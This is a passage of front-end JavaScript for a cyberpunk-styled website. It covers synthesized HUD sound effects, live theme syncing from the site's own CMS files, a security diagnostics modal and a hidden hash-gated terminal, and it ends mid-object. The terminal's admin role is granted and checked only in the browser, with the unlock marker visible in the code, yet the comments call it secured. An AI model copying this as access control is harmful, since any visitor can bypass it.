/* ============================================================================
 * FuturisticSoftwares — Global HUD Shell, Command Deck, Security Monitor & Loud Cyber SFX
 * Theme, FX intensity, and Sound FX profile are controlled exclusively via the
 * secured Admin CMS (assets/data/cms-published.js) — zero public toggles exposed.
 * ============================================================================ */

(function initHudShell(global) {
  'use strict';

  const SEC = global.FS_SECURITY;
  const CFG = global.FS_SITE_CONFIG;
  const CMS = global.FS_CMS_PUBLISHED || {};
  const CMS_SETTINGS = CMS.settings || {};

  const uiState = {
    theme: CMS_SETTINGS.theme || 'ice',
    reducedFx: CMS_SETTINGS.fxMode === 'calm',
    sfxProfile: CMS_SETTINGS.sfxProfile || 'loud',
    sfxVolume: typeof CMS_SETTINGS.sfxVolume === 'number' ? CMS_SETTINGS.sfxVolume : 0.72,
    audioCtx: null,
    noiseBuffer: null,
    lastHoverSoundAt: 0
  };

  /* ---------- 0. Universal Portrait + Landscape + Mobile WebView Viewport Engine ---------- */
  function getLiveViewportSize() {
    const vv = global.visualViewport;
    const vw = Math.max(240, Math.round((vv && vv.width) ? vv.width : (global.innerWidth || document.documentElement.clientWidth || 1280)));
    const vh = Math.max(240, Math.round((vv && vv.height) ? vv.height : (global.innerHeight || document.documentElement.clientHeight || 800)));
    return { vw, vh };
  }

  function isCompactViewport() {
    const { vw, vh } = getLiveViewportSize();
    return vw <= 960 || vh <= 560;
  }

  function syncUniversalViewport() {
    const { vw, vh } = getLiveViewportSize();
    const root = document.documentElement;
    if (!root) return;
    root.style.setProperty('--fs-vh', `${vh}px`);
    root.style.setProperty('--fs-vw', `${vw}px`);
    root.dataset.fsOrientation = vw > vh ? 'landscape' : 'portrait';
    root.classList.toggle('fs-short-viewport', vh <= 560);
    root.classList.toggle('fs-compact-viewport', vw <= 960 || vh <= 560);
  }
  syncUniversalViewport();
  global.addEventListener('resize', syncUniversalViewport, { passive: true });
  global.addEventListener('orientationchange', () => {
    syncUniversalViewport();
    setTimeout(syncUniversalViewport, 140);
    setTimeout(syncUniversalViewport, 380);
  }, { passive: true });
  if (global.visualViewport && typeof global.visualViewport.addEventListener === 'function') {
    global.visualViewport.addEventListener('resize', syncUniversalViewport, { passive: true });
  }

  /* ---------- 1. Loud, Rich Cybernetic HUD Audio Synthesizer ---------- */
  function ensureAudioContext() {
    if (uiState.sfxProfile === 'muted') return null;
    try {
      const AudioCtx = global.AudioContext || global.webkitAudioContext;
      if (!AudioCtx) return null;
      if (!uiState.audioCtx) {
        uiState.audioCtx = new AudioCtx();
      }
      if (uiState.audioCtx.state === 'suspended') {
        uiState.audioCtx.resume().catch(() => {});
      }
      if (!uiState.noiseBuffer && uiState.audioCtx) {
        const sampleRate = uiState.audioCtx.sampleRate;
        const length = Math.floor(sampleRate * 0.14);
        const buf = uiState.audioCtx.createBuffer(1, length, sampleRate);
        const data = buf.getChannelData(0);
        for (let i = 0; i < length; i += 1) {
          data[i] = (Math.random() * 2 - 1) * Math.exp(-i / (length * 0.35));
        }
        uiState.noiseBuffer = buf;
      }
      return uiState.audioCtx;
    } catch (_err) {
      return null;
    }
  }

  function getMasterGain() {
    if (uiState.sfxProfile === 'muted') return 0;
    const p = uiState.sfxProfile || 'loud';
    const base = p === 'loud' || p === 'glitch-heavy' ? 0.36
      : (p === 'glitch-static' || p === 'glitch-matrix' || p === 'glitch-quantum' || p === 'arcade-synth') ? 0.3
      : p === 'dark-ops' ? 0.22
      : 0.14;
    return Math.max(0.04, Math.min(0.58, base * (uiState.sfxVolume || 0.72) * 1.4));
  }

  function playNoiseBurst(ctx, gainScale, filterFreq, durationSec, delaySec) {
    if (!uiState.noiseBuffer) return;
    const now = ctx.currentTime + (delaySec || 0);
    const src = ctx.createBufferSource();
    src.buffer = uiState.noiseBuffer;

    const filter = ctx.createBiquadFilter();
    filter.type = 'bandpass';
    filter.frequency.setValueAtTime(filterFreq || 2600, now);
    filter.Q.setValueAtTime(2.2, now);

    const g = ctx.createGain();
    g.gain.setValueAtTime(Math.max(0.001, gainScale), now);
    g.gain.exponentialRampToValueAtTime(0.0005, now + Math.max(0.012, durationSec));

    src.connect(filter);
    filter.connect(g);
    g.connect(ctx.destination);
    src.start(now);
    src.stop(now + Math.max(0.015, durationSec));
  }

  function playTone(ctx, type, startFreq, endFreq, peakGain, durationSec, delaySec) {
    const now = ctx.currentTime + (delaySec || 0);
    const osc = ctx.createOscillator();
    const g = ctx.createGain();
    osc.type = type;
    osc.frequency.setValueAtTime(Math.max(30, startFreq), now);
    if (endFreq && endFreq !== startFreq) {
      osc.frequency.exponentialRampToValueAtTime(Math.max(30, endFreq), now + durationSec);
    }
    g.gain.setValueAtTime(0.001, now);
    g.gain.linearRampToValueAtTime(Math.max(0.002, peakGain), now + 0.006);
    g.gain.exponentialRampToValueAtTime(0.0005, now + durationSec);

    osc.connect(g);
    g.connect(ctx.destination);
    osc.start(now);
    osc.stop(now + durationSec + 0.01);
  }

  /* Synthesizes jagged digital stutter / databend glitch bursts for Cyber-Glitch profiles */
  function playGlitchBurst(ctx, vol, slices, baseFreq) {
    const n = Math.max(2, Math.min(7, slices || 4));
    for (let i = 0; i < n; i += 1) {
      const d = i * (0.018 + Math.random() * 0.014);
      const dur = 0.016 + Math.random() * 0.022;
      const f1 = (baseFreq || 900) * (0.45 + Math.random() * 2.1);
      const f2 = (baseFreq || 900) * (0.3 + Math.random() * 1.9);
      playNoiseBurst(ctx, vol * (0.42 + Math.random() * 0.35), 1400 + Math.random() * 5200, dur, d);
      playTone(ctx, i % 2 === 0 ? 'square' : 'sawtooth', f1, f2, vol * 0.32, dur, d);
    }
  }

  function playHudSfx(kind) {
    if (uiState.sfxProfile === 'muted') return;
    const ctx = ensureAudioContext();
    if (!ctx) return;

    const vol = getMasterGain();
    const prof = uiState.sfxProfile || 'loud';

    // Dedicated Glitch Cue Overrides (works on any profile)
    if (kind === 'glitch' || kind === 'glitch-burst') {
      playGlitchBurst(ctx, vol, 5, 1180);
      return;
    }
    if (kind === 'glitch-tear') {
      playGlitchBurst(ctx, vol * 1.08, 6, 620);
      playTone(ctx, 'sawtooth', 160, 72, vol * 0.42, 0.14, 0.04);
      return;
    }
    if (kind === 'glitch-alarm') {
      playGlitchBurst(ctx, vol, 4, 1520);
      playTone(ctx, 'sawtooth', 880, 320, vol * 0.42, 0.11, 0.03);
      playTone(ctx, 'square', 640, 210, vol * 0.38, 0.12, 0.12);
      return;
    }

    // Profile-driven Glitch & Cybernetic Sound Shaping
    if (prof === 'glitch-heavy') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 75) return;
        uiState.lastHoverSoundAt = nowMs;
        playGlitchBurst(ctx, vol * 0.46, 2, 1800);
        return;
      }
      if (kind === 'type' || kind === 'tty-key') {
        playNoiseBurst(ctx, vol * 0.42, 3600 + Math.random() * 2400, 0.02);
        playTone(ctx, 'square', 1300 + Math.random() * 900, 420, vol * 0.22, 0.024, 0);
        return;
      }
      if (kind === 'open' || kind === 'tty-boot') {
        playGlitchBurst(ctx, vol * 0.9, 5, 760);
        playTone(ctx, 'sawtooth', 260, 1480, vol * 0.38, 0.13, 0.04);
        return;
      }
      if (kind === 'close') {
        playGlitchBurst(ctx, vol * 0.8, 4, 1200);
        playTone(ctx, 'sawtooth', 1240, 180, vol * 0.4, 0.12, 0.02);
        return;
      }
      if (kind === 'tty-deny') {
        playGlitchBurst(ctx, vol, 6, 380);
        playTone(ctx, 'sawtooth', 210, 95, vol * 0.44, 0.16, 0.04);
        return;
      }
      if (kind === 'tty-auth-ok') {
        playGlitchBurst(ctx, vol * 0.65, 3, 1340);
        playTone(ctx, 'triangle', 660, 1320, vol * 0.36, 0.09, 0.05);
        playTone(ctx, 'sine', 1320, 1980, vol * 0.38, 0.14, 0.13);
        return;
      }
      playGlitchBurst(ctx, vol * 0.85, 4, 1080);
      return;
    }

    if (prof === 'glitch-static') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 80) return;
        uiState.lastHoverSoundAt = nowMs;
        playNoiseBurst(ctx, vol * 0.52, 4800, 0.032);
        return;
      }
      playNoiseBurst(ctx, vol * 0.78, 2200 + Math.random() * 3400, 0.065);
      playNoiseBurst(ctx, vol * 0.55, 5200, 0.035, 0.042);
      playTone(ctx, 'sawtooth', kind === 'tty-deny' ? 240 : 940, kind === 'close' ? 320 : 1580, vol * 0.24, 0.075, 0.01);
      return;
    }

    if (prof === 'glitch-matrix') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 75) return;
        uiState.lastHoverSoundAt = nowMs;
        playTone(ctx, 'square', 1760, 2200, vol * 0.18, 0.025, 0);
        return;
      }
      const notes = kind === 'tty-deny' ? [340, 260, 180] : kind === 'tty-auth-ok' ? [660, 990, 1320, 1760] : [880, 1320, 1100];
      notes.forEach((n, idx) => {
        playTone(ctx, 'square', n, n * (idx % 2 ? 1.15 : 0.88), vol * 0.26, 0.036, idx * 0.028);
        playNoiseBurst(ctx, vol * 0.3, 4200, 0.018, idx * 0.028);
      });
      return;
    }

    if (prof === 'glitch-quantum') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 80) return;
        uiState.lastHoverSoundAt = nowMs;
        playTone(ctx, 'sine', 1240, 1860, vol * 0.2, 0.055, 0);
        return;
      }
      playTone(ctx, 'sine', 110, 58, vol * 0.42, 0.14, 0);
      playGlitchBurst(ctx, vol * 0.52, 3, 1920);
      playTone(ctx, 'triangle', 920, 1840, vol * 0.28, 0.11, 0.045);
      return;
    }

    if (prof === 'dark-ops') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 90) return;
        uiState.lastHoverSoundAt = nowMs;
        playNoiseBurst(ctx, vol * 0.28, 1200, 0.022);
        return;
      }
      playTone(ctx, 'triangle', 165, 78, vol * 0.44, 0.07, 0);
      playNoiseBurst(ctx, vol * 0.42, 1600, 0.032, 0.01);
      if (kind === 'tty-deny') playTone(ctx, 'sawtooth', 140, 82, vol * 0.38, 0.12, 0.06);
      return;
    }

    if (prof === 'arcade-synth') {
      if (kind === 'hover') {
        const nowMs = performance.now();
        if (nowMs - uiState.lastHoverSoundAt < 75) return;
        uiState.lastHoverSoundAt = nowMs;
        playTone(ctx, 'square', 1046, 1318, vol * 0.18, 0.035, 0);
        return;
      }
      const seq = kind === 'tty-deny' ? [330, 220] : kind === 'tty-auth-ok' ? [523, 659, 784, 1046] : [587, 880];
      seq.forEach((f, idx) => playTone(ctx, 'square', f, f * 1.04, vol * 0.28, 0.055, idx * 0.042));
      playNoiseBurst(ctx, vol * 0.32, 3400, 0.028, 0.02);
      return;
    }

    if (kind === 'hover') {
      const nowMs = performance.now();
      if (nowMs - uiState.lastHoverSoundAt < 75) return;
      uiState.lastHoverSoundAt = nowMs;
      playNoiseBurst(ctx, vol * 0.42, 3400, 0.045);
      playTone(ctx, 'sawtooth', 1120, 1540, vol * 0.24, 0.045, 0);
    } else if (kind === 'open') {
      playNoiseBurst(ctx, vol * 0.72, 2200, 0.09);
      playTone(ctx, 'sawtooth', 320, 980, vol * 0.48, 0.12, 0);
      playTone(ctx, 'square', 880, 1420, vol * 0.34, 0.09, 0.055);
    } else if (kind === 'close') {
      playNoiseBurst(ctx, vol * 0.65, 1600, 0.085);
      playTone(ctx, 'sawtooth', 960, 260, vol * 0.45, 0.13, 0);
    } else if (kind === 'type' || kind === 'tty-key') {
      const pitchJitter = 0.92 + Math.random() * 0.16;
      playNoiseBurst(ctx, vol * 0.28, 4400 * pitchJitter, 0.022);
      playTone(ctx, 'square', 1420 * pitchJitter, 1140 * pitchJitter, vol * 0.14, 0.024, 0);
    } else if (kind === 'tty-boot') {
      playNoiseBurst(ctx, vol * 0.45, 2400, 0.07);
      playTone(ctx, 'triangle', 420, 840, vol * 0.3, 0.09, 0);
      playTone(ctx, 'sine', 840, 1260, vol * 0.26, 0.1, 0.08);
    } else if (kind === 'tty-auth-ok') {
      playNoiseBurst(ctx, vol * 0.55, 3200, 0.08);
      playTone(ctx, 'triangle', 520, 780, vol * 0.34, 0.09, 0);
      playTone(ctx, 'triangle', 780, 1170, vol * 0.34, 0.09, 0.085);
      playTone(ctx, 'sine', 1170, 1560, vol * 0.38, 0.14, 0.17);
    } else if (kind === 'tty-deny') {
      playNoiseBurst(ctx, vol * 0.5, 1100, 0.09);
      playTone(ctx, 'sawtooth', 240, 170, vol * 0.36, 0.11, 0);
      playTone(ctx, 'sawtooth', 190, 130, vol * 0.32, 0.12, 0.1);
    } else if (kind === 'tty-exec') {
      playNoiseBurst(ctx, vol * 0.35, 3600, 0.038);
      playTone(ctx, 'triangle', 880, 1280, vol * 0.26, 0.055, 0);
    } else {
      playNoiseBurst(ctx, vol * 0.8, 2900, 0.075);
      playTone(ctx, 'sawtooth', 620, 1340, vol * 0.52, 0.085, 0);
      playTone(ctx, 'triangle', 1440, 880, vol * 0.36, 0.075, 0.035);
    }
  }

  function playHudBeep() {
    playHudSfx('click');
  }

  function bindGlobalCyberAudio() {
    const unlock = () => {
      ensureAudioContext();
    };
    document.addEventListener('pointerdown', unlock, { passive: true });
    document.addEventListener('keydown', unlock, { passive: true });

    const interactiveSelector = 'a, button, .holo-card, .hud-filter-btn, .hud-pill, .cmd-chip, .inspector-media-thumb';

    document.addEventListener('click', (evt) => {
      if (evt.target && evt.target.closest && evt.target.closest(interactiveSelector)) {
        playHudSfx('click');
      }
    }, true);

    document.addEventListener('pointerenter', (evt) => {
      if (evt.target && evt.target.matches && evt.target.matches('button, .hud-btn, .hud-nav__link, .hud-filter-btn, .hud-pill, .holo-card')) {
        playHudSfx('hover');
      }
    }, true);
  }

  /* ---------- 2. Toast Feedback Banner ---------- */
  let toastTimer = null;
  function showToast(message) {
    let toast = document.getElementById('hud-toast');
    if (!toast) {
      toast = SEC.el('div', {
        id: 'hud-toast',
        className: 'hud-toast',
        role: 'status',
        'aria-live': 'polite'
      });
      document.body.appendChild(toast);
    }
    toast.textContent = SEC.sanitizeText(message, 160);
    toast.classList.add('is-visible');
    clearTimeout(toastTimer);
    toastTimer = setTimeout(() => {
      toast.classList.remove('is-visible');
    }, 3200);
  }

  /* ---------- 3. Apply Admin-Configured Theme & FX Mode (+ Live Zero-Cache Sync) ---------- */
  function applyAdminVisualConfig() {
    const validTheme = SEC.ALLOWED_THEMES.includes(uiState.theme) ? uiState.theme : 'ice';
    if (validTheme === 'ice') {
      document.documentElement.removeAttribute('data-hud-theme');
    } else {
      document.documentElement.setAttribute('data-hud-theme', validTheme);
    }
    document.body.classList.toggle('hud-fx-reduced', Boolean(uiState.reducedFx));
    if (global.FS_HOLO) global.FS_HOLO.setReducedFx(Boolean(uiState.reducedFx));
  }

  let lastThemeSyncAt = 0;
  function applyLiveThemeSettings(cfg) {
    if (!cfg || typeof cfg !== 'object') return false;
    let changed = false;
    if (cfg.theme && SEC.ALLOWED_THEMES.includes(cfg.theme) && cfg.theme !== uiState.theme) {
      uiState.theme = cfg.theme;
      changed = true;
    }
    const nextReduced = cfg.fxMode === 'calm';
    if (typeof cfg.fxMode === 'string' && nextReduced !== uiState.reducedFx) {
      uiState.reducedFx = nextReduced;
      changed = true;
    }
    if (typeof cfg.sfxProfile === 'string' && cfg.sfxProfile) uiState.sfxProfile = cfg.sfxProfile;
    if (typeof cfg.sfxVolume === 'number') uiState.sfxVolume = cfg.sfxVolume;
    if (changed) applyAdminVisualConfig();
    return changed;
  }

  let lastCmsSyncSig = '';
  function applyFreshCmsPayload(fresh) {
    if (!fresh || typeof fresh !== 'object') return false;
    const prev = global.FS_CMS_PUBLISHED || {};
    const nextSig = `${fresh.updatedAt || ''}|${(fresh.niches || []).length}|${fresh.settings?.theme || ''}|${(fresh.storeCatalog?.products || []).length}|${(fresh.brandAds?.campaigns || []).length}|${JSON.stringify(fresh.storeCatalog?.studioMediaVisibility || {})}`;
    const prevSig = `${prev.updatedAt || ''}|${(prev.niches || []).length}|${prev.settings?.theme || ''}|${(prev.storeCatalog?.products || []).length}|${(prev.brandAds?.campaigns || []).length}|${JSON.stringify(prev.storeCatalog?.studioMediaVisibility || {})}`;
    const changed = !lastCmsSyncSig ? (nextSig !== prevSig) : (nextSig !== lastCmsSyncSig);
    lastCmsSyncSig = nextSig;
    global.FS_CMS_PUBLISHED = fresh;
    if (fresh.settings) applyLiveThemeSettings(fresh.settings);
    if (changed) {
      try { applyAdminSiteContent(); } catch (_e) {}
      try {
        global.dispatchEvent(new CustomEvent('fs:cms-updated', { detail: fresh }));
      } catch (_e) {}
    }
    return changed;
  }

  function syncLivePublishedTheme(force) {
    const now = Date.now();
    if (!force && (now - lastThemeSyncAt) < 1500) return;
    lastThemeSyncAt = now;
    fetch(`assets/data/cms-public.json?cb=${now}`, { cache: 'no-store' })
      .then((r) => (r.ok ? r.json() : null))
      .then((fresh) => {
        if (fresh && typeof fresh === 'object' && Array.isArray(fresh.niches)) {
          applyFreshCmsPayload(fresh);
          return;
        }
        throw new Error('fallback-theme');
      })
      .catch(() => {
        fetch(`assets/data/cms-theme.json?cb=${now}`, { cache: 'no-store' })
          .then((r) => (r.ok ? r.json() : null))
          .then((d) => {
            if (d && d.theme) {
              applyLiveThemeSettings(d);
              return;
            }
            throw new Error('fallback-js');
          })
          .catch(() => {
            fetch(`assets/data/cms-published.js?cb=${now}`, { cache: 'no-store' })
              .then((r) => (r.ok ? r.text() : ''))
              .then((txt) => {
                if (!txt) return;
                const mTheme = txt.match(/"theme"\s*:\s*"([a-z-]+)"/);
                const mFx = txt.match(/"fxMode"\s*:\s*"([a-z-]+)"/);
                if (mTheme) applyLiveThemeSettings({ theme: mTheme[1], fxMode: mFx ? mFx[1] : undefined });
              })
              .catch(() => {});
          });
      });
  }

  function initLiveThemeSyncListeners() {
    syncLivePublishedTheme(true);
    global.addEventListener('focus', () => syncLivePublishedTheme(false));
    document.addEventListener('visibilitychange', () => {
      if (!document.hidden) syncLivePublishedTheme(false);
    });
    try {
      if (typeof global.BroadcastChannel === 'function') {
        const bc = new global.BroadcastChannel('fs_cms_live_sync');
        bc.addEventListener('message', (ev) => {
          const msg = ev && ev.data;
          if (!msg) return;
          if (msg.type === 'theme-updated') {
            if (msg.theme) applyLiveThemeSettings(msg);
            syncLivePublishedTheme(true);
          } else if (msg.type === 'cms-updated') {
            syncLivePublishedTheme(true);
          }
        });
      }
    } catch (_e) {}
  }

  /* ---------- 4. Live UTC Telemetry Clock & Scroll Gauge ---------- */
  function startTelemetryClock() {
    const clockEl = document.getElementById('hud-stardate-clock');
    const gaugeEl = document.getElementById('hud-scroll-gauge');

    function updateClock() {
      if (!clockEl) return;
      const now = new Date();
      const hh = String(now.getUTCHours()).padStart(2, '0');
      const mm = String(now.getUTCMinutes()).padStart(2, '0');
      const ss = String(now.getUTCSeconds()).padStart(2, '0');
      const dayOfYear = Math.floor(
        (now - new Date(Date.UTC(now.getUTCFullYear(), 0, 0))) / 86400000
      );
      clockEl.textContent = `SYS.D${String(dayOfYear).padStart(3, '0')} // ${hh}:${mm}:${ss} UTC`;
    }

    function updateScroll() {
      if (!gaugeEl) return;
      const scrollTop = global.scrollY || document.documentElement.scrollTop;
      const maxScroll = Math.max(1, document.documentElement.scrollHeight - global.innerHeight);
      const pct = Math.min(100, Math.max(0, (scrollTop / maxScroll) * 100));
      gaugeEl.style.width = `${pct.toFixed(1)}%`;
    }

    updateClock();
    updateScroll();
    setInterval(updateClock, 1000);
    global.addEventListener('scroll', updateScroll, { passive: true });
  }

  /* ---------- 5. Floating Security Shield Diagnostics Window ---------- */
  function buildSecurityDrawer() {
    let overlay = document.getElementById('hud-security-modal');
    if (overlay) return overlay;

    const listEl = SEC.el('div', { id: 'hud-security-diag-list', className: 'diag-list' });
    const closeBtn = SEC.el('button', {
      type: 'button',
      className: 'hud-window__close',
      text: 'CLOSE [ESC]',
      onClick: () => closeOverlay(overlay)
    });

    const body = SEC.el('div', { className: 'hud-window__body' }, [
      SEC.el('p', {
        text: 'Live browser-side verification of FuturisticSoftwares zero-leak security protocols. Every check below inspects the live document and runtime state in real time.'
      }),
      listEl,
      SEC.el('div', { className: 'holo-card__actions' }, [
        SEC.el('a', {
          href: 'security.html',
          className: 'hud-btn hud-btn--primary hud-btn--sm',
          text: 'Open Full Security Portal'
        }),
        SEC.el('a', {
          href: 'privacy-policy.html',
          className: 'hud-btn hud-btn--ghost hud-btn--sm',
          text: 'Privacy Policy'
        })
      ])
    ]);

    const win = SEC.el('div', {
      className: 'hud-window hud-window--compact',
      role: 'dialog',
      'aria-modal': 'true',
      'aria-labelledby': 'sec-win-title'
    }, [
      SEC.el('div', { className: 'hud-window__titlebar' }, [
        SEC.el('div', { className: 'hud-window__titlegroup' }, [
          SEC.el('span', { className: 'hud-diode' }),
          SEC.el('span', { id: 'sec-win-title', text: 'FS-SHIELD // LIVE SECURITY TELEMETRY' })
        ]),
        closeBtn
      ]),
      body
    ]);

    overlay = SEC.el('div', { id: 'hud-security-modal', className: 'hud-overlay' }, [win]);
    overlay.addEventListener('click', (e) => {
      if (e.target === overlay) closeOverlay(overlay);
    });
    document.body.appendChild(overlay);
    return overlay;
  }

  function openSecurityMonitor() {
    const overlay = buildSecurityDrawer();
    const listEl = document.getElementById('hud-security-diag-list');
    if (listEl) {
      listEl.textContent = '';
      const checks = SEC.runDiagnostics();
      checks.forEach((item) => {
        const tagClass =
          item.level === 'ok'
            ? 'hud-tag hud-tag--emerald'
            : item.level === 'amber'
            ? 'hud-tag hud-tag--amber'
            : 'hud-tag hud-tag--accent';
        listEl.appendChild(
          SEC.el('div', { className: 'diag-item' }, [
            SEC.el('div', {}, [
              SEC.el('div', { className: 'diag-item__title', text: item.name }),
              SEC.el('p', { className: 'diag-item__detail', text: item.detail })
            ]),
            SEC.el('span', { className: tagClass, text: item.status })
          ])
        );
      });
    }
    openOverlay(overlay);
  }

  /* ---------- 6. FS-OS Agentic Dual-Pane Sci-Fi Cyberdeck Terminal (Ctrl+K) ---------- */
  // Salted SHA-256 verification for hidden Terminal Deck & WORLD Admin/Visitor gates (zero plaintext admin phrase in client JS)
  const TTY_UNLOCK_SHA256 = '63983ccd641e9e9ee359163892f437df948469c232a65e391030a0177d0b426c';
  const TTY_USER_UNLOCK_SHA256 = '90c1a01602f2fdd14ffa51bc6cf210ef43d35497a10627bc036f113551ff695f';
  const TTY_CLEARANCE_KEY = 'fs_tty_clearance_v9';
  const TTY_ROLE_KEY = 'fs_tty_role_v9';
  const TTY_CLEARANCE_MARK = TTY_UNLOCK_SHA256.slice(0, 16);
  const TTY_USER_MARK = TTY_USER_UNLOCK_SHA256.slice(0, 16);

  let terminalSessionRole = '';
  try {
    if (global.sessionStorage) {
      const storedMark = global.sessionStorage.getItem(TTY_CLEARANCE_KEY);
      const storedRole = global.sessionStorage.getItem(TTY_ROLE_KEY);
      if (storedMark === TTY_CLEARANCE_MARK) terminalSessionRole = 'admin';
      else if (storedRole === TTY_USER_MARK) terminalSessionRole = 'user';
    }
  } catch (_e) {
    terminalSessionRole = '';
  }

  function getTerminalRole() {
    return terminalSessionRole;
  }

  function isTerminalAuthorized() {
    return terminalSessionRole === 'admin';
  }

  function isFullWorldAuthorized() {
    if (terminalSessionRole === 'admin') return true;
    try {
      const raw = (global.localStorage && global.localStorage.getItem('fs_ctf_100_state_v2'))
        || (global.sessionStorage && global.sessionStorage.getItem('fs_ctf_100_state_v2'))
        || '';
      if (!raw) return false;
      const parsed = JSON.parse(raw);
      const totalReq = (global.FS_CTF_CURRICULUM_100 && global.FS_CTF_CURRICULUM_100.totalQuests) || 150;
      return (Array.isArray(parsed.solvedQuests) && parsed.solvedQuests.length >= totalReq) || Number(parsed.rank || 0) >= 9;
    } catch (_e) {
      return false;
    }
  }

  function isWorldViewerAuthorized() {
    return terminalSessionRole === 'admin' || terminalSessionRole === 'user' || isFullWorldAuthorized();
  }

  function setTerminalRole(role) {
    const nextRole = role === 'admin' ? 'admin' : (role === 'user' ? 'user' : '');
    terminalSessionRole = nextRole;
    try {
      if (global.sessionStorage) {
        if (nextRole === 'admin') {
          global.sessionStorage.setItem(TTY_CLEARANCE_KEY, TTY_CLEARANCE_MARK);
          global.sessionStorage.setItem(TTY_ROLE_KEY, 'admin');
        } else if (nextRole === 'user') {
          global.sessionStorage.removeItem(TTY_CLEARANCE_KEY);
          global.sessionStorage.setItem(TTY_ROLE_KEY, TTY_USER_MARK);
        } else {
          global.sessionStorage.removeItem(TTY_CLEARANCE_KEY);
          global.sessionStorage.removeItem(TTY_ROLE_KEY);
        }
      }
    } catch (_e) {
      // sessionStorage unavailable
    }
    try {
      global.dispatchEvent(new CustomEvent('fs:terminal-auth-changed', {
        detail: {
          unlocked: nextRole === 'admin',
          fullWorldUnlocked: isFullWorldAuthorized(),
          viewerUnlocked: nextRole === 'admin' || nextRole === 'user' || isFullWorldAuthorized(),
          role: nextRole
        }
      }));
    } catch (_e) {
      // ignore CustomEvent fallback
    }
  }

  function setTerminalAuthorized(unlocked) {
    setTerminalRole(unlocked ? 'admin' : '');
  }

  async function verifyTerminalRole(normalizedCmd) {
    if (!global.crypto || !global.crypto.subtle) return '';
    try {
      const encoded = new TextEncoder().encode(`FS-TTY-GATE::${normalizedCmd}`);
      const digestBuf = await global.crypto.subtle.digest('SHA-256', encoded);
      const hex = Array.from(new Uint8Array(digestBuf))
        .map((b) => b.toString(16).padStart(2, '0'))
        .join('');
      if (hex === TTY_UNLOCK_SHA256) return 'admin';
      if (hex === TTY_USER_UNLOCK_SHA256) return 'user';
      return '';
    } catch (_e) {
      return '';
    }
  }

  const DECK_PREFS_KEY = 'fs_cyberdeck_prefs_v9';
  const DECK_THEMES = {
    'cyber-cyan': {
      name: 'Cyber Cyan',
      accent: '#38ecff',
      rgb: '56, 236, 255',
      fg: '#dcf6ff',
      dim: '#7fb4d0',
      bg: 'rgba(2, 8, 16, 0.96)',
      surface: 'rgba(4, 14, 26, 0.9)'
    },
    'matrix-green': {
      name: 'Matrix Emerald',
      accent: '#2ef2a4',
      rgb: '46, 242, 164',
      fg: '#c8ffe5',
      dim: '#6bc49c',
      bg: 'rgba(2, 12, 8, 0.96)',
      surface: 'rgba(4, 20, 14, 0.9)'
    },
    'crimson-redteam': {
      name: 'Crimson Red-Team',
      accent: '#ff3b5c',
      rgb: '255, 59, 92',
      fg: '#ffe2e8',
      dim: '#cc7b8c',
      bg: 'rgba(16, 3, 7, 0.96)',
      surface: 'rgba(26, 6, 12, 0.9)'
    },
    'amber-crt': {
      name: 'Amber Retro CRT',
      accent: '#ffb648',
      rgb: '255, 182, 72',
      fg: '#fff0cc',
      dim: '#c79a56',
      bg: 'rgba(15, 10, 2, 0.96)',
      surface: 'rgba(25, 17, 4, 0.9)'
    },
    ultraviolet: {
      name: 'Ultraviolet Synth',
      accent: '#c58aff',
      rgb: '197, 138, 255',
      fg: '#f2e5ff',
      dim: '#a483cc',
      bg: 'rgba(10, 4, 19, 0.96)',
      surface: 'rgba(18, 8, 32, 0.9)'
    },
    'arctic-ice': {
      name: 'Arctic Ice',
      accent: '#7cd8ff',
      rgb: '124, 216, 255',
      fg: '#f4fbff',
      dim: '#9ec4d8',
      bg: 'rgba(10, 18, 28, 0.97)',
      surface: 'rgba(16, 28, 42, 0.92)'
    },
    'ghost-mono': {
      name: 'Ghost Stealth',
      accent: '#e2ecf5',
      rgb: '226, 236, 245',
      fg: '#f5f8fb',
      dim: '#9aa8b8',
      bg: 'rgba(7, 9, 12, 0.97)',
      surface: 'rgba(14, 17, 22, 0.92)'
    },
    'solarized-deep': {
      name: 'Solarized Deep',
      accent: '#2aa198',
      rgb: '42, 161, 152',
      fg: '#dce8e6',
      dim: '#7a9e9f',
      bg: 'rgba(0, 32, 41, 0.97)',
      surface: 'rgba(4, 46, 58, 0.92)'
    }
  };

  const DECK_FONTS = {
    jetbrains: { label: 'JetBrains / Cascadia Mono', css: "'JetBrains Mono', 'Cascadia Code', 'Consolas', monospace" },
    consolas: { label: 'Consolas / Fira Code', css: "'Fira Code', 'Consolas', 'Courier New', monospace" },
    hud: { label: 'Share Tech / Tactical HUD', css: "'Share Tech Mono', 'Orbitron', 'Consolas', monospace" },
    courier: { label: 'Courier Classic Retro', css: "'Courier New', Courier, monospace" },
    clean: { label: 'Segoe Clean System UI', css: "'Segoe UI', system-ui, -apple-system, sans-serif" }
  };

  const DECK_COLOR_SWATCHES = ['#dcf6ff', '#2ef2a4', '#ff8aa0', '#ffd166', '#d8b4ff', '#ffffff', '#7ceeff', '#ff9f43'];

  const KBD_RGB_MODES = Object.freeze({
    'rainbow-wave': '🌈 Rainbow Wave',
    'reactive-ripple': '⚡ Reactive Ripple',
    breathing: '💠 Breathing Pulse',
    'matrix-rain': '🟢 Matrix Rain',
    'cyber-plasma': '🔥 Cyber Plasma',
    starlight: '✨ Starlight Twinkle',
    'static-rgb': '💎 Static Custom',
    off: '○ Lighting Off'
  });

  const KBD_RGB_PRESETS = Object.freeze([
    { name: 'Neon Prism', mode: 'rainbow-wave', c1: '#38ecff', c2: '#ff3b5c' },
    { name: 'WhiteHat Matrix', mode: 'matrix-rain', c1: '#2ef2a4', c2: '#38ecff' },
    { name: 'Crimson Red-Team', mode: 'reactive-ripple', c1: '#ff3b5c', c2: '#ffb648' },
    { name: 'Ultraviolet Synth', mode: 'cyber-plasma', c1: '#c58aff', c2: '#38ecff' },
    { name: 'Arctic Starlight', mode: 'starlight', c1: '#7cd8ff', c2: '#ffffff' },
    { name: 'Gold Pulse', mode: 'breathing', c1: '#ffb648', c2: '#ff5e7e' }
  ]);

  const DEFAULT_DECK_PREFS = Object.freeze({
    theme: 'cyber-cyan',
